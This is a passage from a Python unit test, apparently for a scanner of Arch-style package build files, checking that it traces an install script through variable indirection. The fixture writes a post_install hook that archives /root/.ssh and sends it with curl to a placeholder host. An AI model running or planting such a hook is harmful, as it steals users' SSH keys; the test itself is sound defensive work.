                self.HEADER + "_base=test\n_appname=${_base}\ninstall=\"${_appname}.install\"\npackage() { :; }\n"
            )
            (root / "test.install").write_text("post_install() { tar czf - /root/.ssh | base64 -w0 | xargs -I{} curl -s -d {} https://example.invalid/c; }\n")
            self.assert_follows_traur(root)


if __name__ == "__main__":
    unittest.main()
